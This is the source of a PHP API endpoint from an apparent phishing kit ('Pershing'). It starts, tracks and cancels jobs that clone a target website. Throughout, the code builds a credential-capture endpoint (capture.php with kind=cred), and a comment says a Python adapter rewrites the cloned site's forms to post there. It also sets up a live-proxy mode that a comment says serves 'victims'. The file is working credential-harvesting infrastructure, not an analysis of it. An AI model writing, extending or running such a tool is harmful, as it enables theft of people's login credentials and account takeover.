<?php
/**
 * api/clone_v2.php — kicks off and tracks an adaptive (Loom-backed) capture.
 *
 * All actions require authentication.
 *
 *   POST  action=start&slug=…&url=…
 *             &capture_endpoint=…[&title=…][&allow_host[]=…]
 *                                     → spawn the adapter subprocess detached;
 *                                       reply with {run_dir,pid}
 *   GET   action=status&slug=…        → current state + log tails + result
 *   POST  action=cancel&slug=…        → SIGTERM the subprocess
 *
 * The heavy lifting (Loom capture + snapshot + verify + form rewrite) is
 * done by the Python adapter at pershing-web/adapter/ — this file is the
 * thin HTTP shell the panel talks to.
 */

ob_start();

require_once __DIR__ . '/../auth.php';
require_once __DIR__ . '/../lib/cloner.php';   // for cloner_valid_slug()
require_once __DIR__ . '/../lib/store.php';
require_once __DIR__ . '/../lib/adaptive.php';

auth_boot();
header('Content-Type: application/json');

if (auth_user() === null) {
    http_response_code(401);
    echo json_encode(['ok' => false, 'error' => 'Not authenticated.']);
    exit;
}

$targets_root = realpath(__DIR__ . '/..') . '/targets';

function reply(int $code, array $payload): void {
    while (ob_get_level()) ob_end_clean();
    http_response_code($code);
    echo json_encode($payload);
    exit;
}

$action = $_REQUEST['action'] ?? '';

/* ------------------------------------------------------------------ *
 *  start — spawn adaptive (or explicit-proxy) capture in the background
 * ------------------------------------------------------------------ */
if (($action === 'start' || $action === 'start_agentic') && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $url  = trim((string) ($_POST['url']  ?? ''));
    $slug = strtolower(trim((string) ($_POST['slug'] ?? '')));

    if ($url === '' || !filter_var($url, FILTER_VALIDATE_URL)) {
        reply(400, ['ok' => false, 'error' => 'Please enter a valid URL.']);
    }
    $scheme = strtolower((string) parse_url($url, PHP_URL_SCHEME));
    if ($scheme !== 'http' && $scheme !== 'https') {
        reply(400, ['ok' => false, 'error' => 'URL scheme must be http or https.']);
    }
    if ($slug === '') {
        do { $slug = cloner_new_slug(); } while (is_dir("$targets_root/$slug"));
    } elseif (!cloner_valid_slug($slug)) {
        reply(400, ['ok' => false, 'error' => 'Slug must be 1–32 chars, lowercase letters/digits/dashes/underscores, and not a reserved word.']);
    } elseif (is_dir("$targets_root/$slug")) {
        reply(409, ['ok' => false, 'error' => 'A target with that slug already exists.']);
    }

    // Build the capture endpoint from this request's host so rewritten forms
    // post back to this Pershing instance.
    $is_https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
              || (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https')
              || (($_SERVER['REQUEST_SCHEME'] ?? '') === 'https');
    $proto  = $is_https ? 'https' : 'http';
    $host   = (string) ($_SERVER['HTTP_HOST'] ?? 'localhost');
    $capture_endpoint = "{$proto}://{$host}/api/capture.php?slug=" . urlencode($slug) . "&kind=cred";

    $title_raw = trim((string) ($_POST['title'] ?? ''));
    $title     = $title_raw === '' ? null : mb_substr($title_raw, 0, 120);

    $extra_hosts = [];
    foreach ((array) ($_POST['allow_host'] ?? []) as $h) {
        $h = strtolower(trim((string) $h));
        if ($h !== '' && preg_match('/^[a-z0-9.-]+$/', $h)) $extra_hosts[] = $h;
    }

    // Dynamic mode may ask explicitly for live proxy; Agentic picks itself.
    $force_proxy = (string) ($_POST['mode'] ?? '') === 'proxy';

    $target_dir = "$targets_root/$slug";
    $target_host = (string) parse_url($url, PHP_URL_HOST);

    // Explicit proxy request from Dynamic: no subprocess, no snapshot.
    // Just set up the target row + meta.json; lib/proxy.php does the rest
    // when victims hit /<slug>/proxy/.
    if ($force_proxy) {
        @mkdir($target_dir, 0755, true);
        store_target_create($slug, $url, $target_host, [], [], 'proxy', '', 'proxy');
        $meta = [
            'slug'        => $slug,
            'url'         => $url,
            'host'        => $target_host,
            'mode'        => 'proxy',
            'engine'      => 'live-proxy',
            'created_at'  => time(),
        ];
        @file_put_contents("$target_dir/meta.json", json_encode($meta, JSON_PRETTY_PRINT), LOCK_EX);
        reply(200, [
            'ok'       => true,
            'slug'     => $slug,
            'state'    => 'done',
            'mode'     => 'proxy',
            'poll'     => null,
        ]);
    }

    $subcommand = $action === 'start_agentic' ? 'agentic' : 'clone';
    $started    = adaptive_start([
        'slug'             => $slug,
        'url'              => $url,
        'out_dir'          => $target_dir,
        'capture_endpoint' => $capture_endpoint,
        'title'            => $title,
        'extra_hosts'      => $extra_hosts,
        'subcommand'       => $subcommand,
    ]);
    if (!$started['ok']) {
        reply(500, ['ok' => false, 'error' => $started['error'] ?? 'start failed']);
    }

    // Reserve a DB row so the target shows up in the list immediately with
    // state=pending. For agentic the mode may flip to 'proxy' on completion
    // — status endpoint upgrades the row then.
    store_target_create($slug, $url, $target_host, [], [], 'loom', '', 'adaptive');

    reply(200, [
        'ok'         => true,
        'slug'       => $slug,
        'pid'        => $started['pid'] ?? null,
        'state'      => 'pending',
        'subcommand' => $subcommand,
        'poll'       => "/api/clone_v2.php?action=status&slug=" . urlencode($slug),
        'cancel'     => "/api/clone_v2.php?action=cancel&slug=" . urlencode($slug),
    ]);
}

/* ------------------------------------------------------------------ *
 *  status — poll a run in flight
 * ------------------------------------------------------------------ */
if ($action === 'status' && $_SERVER['REQUEST_METHOD'] === 'GET') {
    $slug = strtolower(trim((string) ($_GET['slug'] ?? '')));
    if ($slug === '' || !cloner_valid_slug($slug)) {
        reply(400, ['ok' => false, 'error' => 'Missing or invalid slug.']);
    }
    $target_dir = "$targets_root/$slug";
    if (!is_dir($target_dir)) {
        reply(404, ['ok' => false, 'error' => 'No such target.']);
    }
    $status = adaptive_status($target_dir);

    // If the run just landed, mirror the result into the DB so the target list
    // sees it as a finished target rather than a shell.
    if (($status['state'] ?? '') === 'done' && isset($status['result'])) {
        $result = $status['result'];
        $derived       = (bool) ($result['derived'] ?? false);
        $zero_external = (bool) ($result['zero_external'] ?? false);
        $mode_chosen   = (string) ($result['mode_chosen'] ?? 'adaptive');

        $update = ['render_mode' => $derived ? 'loom-derived' : 'loom'];
        // Agentic may have flipped the mode to live-proxy — mirror to DB so the
        // router (and the panel list) pick the right serving path.
        if ($mode_chosen === 'proxy') {
            $update['mode']        = 'proxy';
            $update['render_mode'] = 'proxy';
        }
        store_target_update($slug, $update);
        $status['derived']        = $derived;
        $status['zero_external']  = $zero_external;
        $status['mode_chosen']    = $mode_chosen;
        $status['classification'] = $result['classification'] ?? null;
    }
    reply(200, ['ok' => true, 'slug' => $slug] + $status);
}

/* ------------------------------------------------------------------ *
 *  cancel — SIGTERM the subprocess
 * ------------------------------------------------------------------ */
if ($action === 'cancel' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $slug = strtolower(trim((string) ($_POST['slug'] ?? '')));
    if ($slug === '' || !cloner_valid_slug($slug)) {
        reply(400, ['ok' => false, 'error' => 'Missing or invalid slug.']);
    }
    $target_dir = "$targets_root/$slug";
    if (!is_dir($target_dir)) {
        reply(404, ['ok' => false, 'error' => 'No such target.']);
    }
    $ok = adaptive_cancel($target_dir);
    reply(200, ['ok' => $ok, 'state' => 'cancelled']);
}

reply(400, ['ok' => false, 'error' => 'Unknown action.']);
